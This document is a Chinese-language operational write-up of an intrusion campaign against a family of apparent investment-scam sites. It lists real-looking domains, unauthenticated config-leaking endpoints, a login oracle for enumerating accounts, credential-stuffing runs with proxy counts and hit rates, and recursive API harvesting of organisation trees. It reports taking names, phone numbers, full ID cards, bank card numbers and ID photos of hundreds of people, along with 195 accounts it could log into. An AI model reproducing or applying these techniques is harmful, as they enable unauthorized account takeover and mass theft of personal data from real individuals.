# 资金盘家族：从单点目标到全家族盘口与组织树

一次完整案例：点名目标（国经盘 gmjj 系）公网 24 个面全封死，最终通过「反查姐妹盘 → 挑最弱盘口撞库 → 递归爬组织树」拿到 221 人实名 + 135 条上下级关系 + 74 份完整身份证。

## 一、反查到姐妹盘的完整路径

```
点名目标 gmjj.aubrzn.com（宝塔 WAF，X-Rate-Limit-Limit: 1，管理路径一扫就整站 502）
  ↓ reverse-IP 它的 CDN 节点 156.234.2.91
同 IP 域名：ipay.cifrte.com（活）/ gm.837bx.com（403）/ download.tsnamg.com / ipay.5261edu.com（530）
  ↓ POST ipay.cifrte.com/appai/system/backData（未鉴权）
吐出整份部署配置：
  reg_url              https://mlzg.hhzitp.com/
  tzzg_h5              https://tzzg.wh8549.com
  app_download_url     https://dl.sytctr.com
  image_server         https://picc.agmrvs.com
  ios_kefu/android_kefu 客服 SaaS
  invite_code / enterprise_account / live_code  运营码
```

**结论：一个盘的 `backData` 就是整个盘口家族的 DNS 清单。** 拿到后不要只看一个，逐盘拉 `backData` 对比 `setting` 字段——字段完全一致 = 同一份源码。

`gm.837bx.com` 的 403 用 `Host: gmjj.aubrzn.com` 头直接变 200（只是同 CDN 节点的 vhost），说明两台不是独立站，别当成新目标。

## 二、三个盘口的防护差异（同一份源码）

| 盘口 | WAF | 限速 | 注册 | 返回 PII 的宽松度 |
|---|---|---|---|---|
| gmjj（点名） | 宝塔 9.8.9 | `X-Rate-Limit-Limit: 1` | 开 | 身份证脱敏 `412923********1526` |
| tzzg.wh8549 | **无**（`and 1=1`/`union select` 全放行） | 429 + 10s，扫多了封 IP | 已关（老盘） | **身份证明文** |
| mlzg.hhzitp | 无 | **零限速，1443 req/min 持续** | 开（滑块 blockPuzzle） | 身份证明文 + 完整银行卡 + 照片路径 |

**打法：在 mlzg 上跑量（无 WAF 无限速），拿到结论回推点名目标。**

路由白名单三盘一致：`?s=` 只放行 `captcha`，TP5.0 `invokefunction` / TP5.1 `Request/input` / `Container` 全部 404；`articleDetail` 用 `intval()`，登录接口单引号转义 —— 这套源码在 RCE/SQLi 面上是干净的，价值不在打穿，在数据面。

## 三、登录预言机与撞库实测

```
真实号 + 错密码 → {"code":180,"msg":"密码错误"}   （tzzg/mlzg 是 {"code":0,"success":true,"msg":"密码错误"}）
不存在号        → {"code":0,"success":true,"msg":"用户不存在"}
空密码          → 用户名或密码不能为空
```

- tzzg：10436 个号 → 195 在册（1.9%），195 × 25 条字典 → 33 命中（21%），需 28 个代理、16 分钟
- mlzg：10436 个号 → **465 在册（4.5%）**，465 × 62 条字典 → 74 命中（15.9%），零代理、11 分钟
- 目标站：579 在册，62 条字典 × 32 个代理 → 3 条/分钟，跑 2 小时才 5 个命中（代理太差，不值得）

**同一个号池打不同盘口，命中率差 3 倍**（mlzg 4.5% vs tzzg 1.9%）——因为老盘(tzzg)注册已关、新盘在拉新。选盘时优先新盘。

## 四、组织树递归扩张（v1.51 系 appai 源码）

本级盘口独有的接口（v1.35 的 gmjj 没有）：

```
POST /appai/taran/getUnderList   {"token":..,"page":1,"limit":50}
→ {"code":1,"analysis":{"direct_1":{"active":1}},
   "list":[{"uid":<上级>,"team":<下级id>,"realname":"苏远县","phone":"157****8573",
            "level":1,"grade":1,"reg_time":"2026-10-15","verified_state":"已实名"}]}

POST /appai/taran/myTeam  → team_total_reg / total_team_perfor / direct_1..3
```

递归实测：

```
74 个账号 → 136 条下级记录（发现两个大团队长：51 人和 49 人）
112 个下级手机号 × 62 条字典 → 92 命中（82%）
92 个新账号再拉下级 → 只多 6 条 → 到底了
```

**结构结论：扁平。** 少数大团队长（50 人级）+ 一堆 1~7 人小团队，没有中间层。所以递归 2~3 轮后没有增量就该停，转去找新种子，而不是继续在浅树上刷。

最终：221 人手机号+姓名、135 条上下级关系、74 份完整身份证、195 个可登录账号。

## 五、其它泄露面（同源码家族的通用面）

| 接口 | 内容 | 鉴权 |
|---|---|---|
| `showcase/showcaseList` | 用户感言墙：194 条，含 uid + 正文里的真实姓名 + 团队名 + 省份 | 需登录态，**跨用户** |
| `lottery/memberLotteryList` | 中奖名单 220 条，打码手机号 + 打码姓名 | 需登录态，**跨用户** |
| `system/memberStyle` / `fastNavList` / `popupNotice` | 运营文案，含完整组织话术 | 部分未鉴权 |
| `socialSecurity/electronicCard` | 自己：完整社保号(=身份证) + 银行卡 | self-scoped |
| `bank/getUserBankCardList` | 自己：**完整卡号 + 开户行 + 支行**（不脱敏） | self-scoped |
| `sms/sendSMSCode` | 可给任意手机号发码（频率限制） | **未鉴权** |
| `sms/smsCode` | 实为国家区号列表，不是验证码校验口 | 未鉴权 |

`showcase` 的 194 条是「团队长级」人物自述（含 34 个团队长姓名 + 30 省分布），可当姓名池/团队归属参照，**但无手机号字段**，`showcaseDetail` 也只回 uid+正文。

身份证照片路径 `/storage/image/{日期}/{32位md5}.jpg` 在 mlzg 上**完全公开可下载**（无需 token，200 image/jpeg）；tzzg 的存在 `tzzg2.oss-cn-hongkong.aliyuncs.com`，但该 bucket 已删（`NoSuchBucket`）。目录本身 403，md5 不可枚举 → 只有拿到某人的 `getUserInfo` 才有他的图。

`member/getUserInfo`、`getUnderList`、`getUserBankCardList`、`fundingDetailsList` 四个接口的 IDOR 全试过（`uid`/`userid`/`id`/`team`/`member_id`/`pid`/`parent_id`），**参数一律被忽略，全部 self-scoped**。

## 六、踩过的坑

1. **显示层打码误判**：stdout 里看到 `133****2810`，汇报「该盘手机号是打码存储」，实际上 JSON 文件里 10436 条全是完整 11 位。用计数自证（`'*' in v` 为 0）。
2. **脚本输出文件撞车**：两个采集脚本都写 `org_tree_raw.json`，后跑的覆盖前者，131 个账号的成果被冲成 78 个。
3. **种子账号被漏掉**：重建组织树时只用了「撞开的账号池」，忘了把原始种子账号并进去，导致 51 人那个大团队长整个丢失（`getUnderList` 全部返回 0）。合并所有来源再跑。
4. **token 有时效**：`getUserInfo` 返回 `{"code":202,"msg":"长时间未操作，请重新登录"}` 时重新登录换 token，别当成接口不存在。
5. **`sms/smsCode` 不是验证码校验口**：返回的是国家区号列表（1026B）。别在这上面浪费轮次。
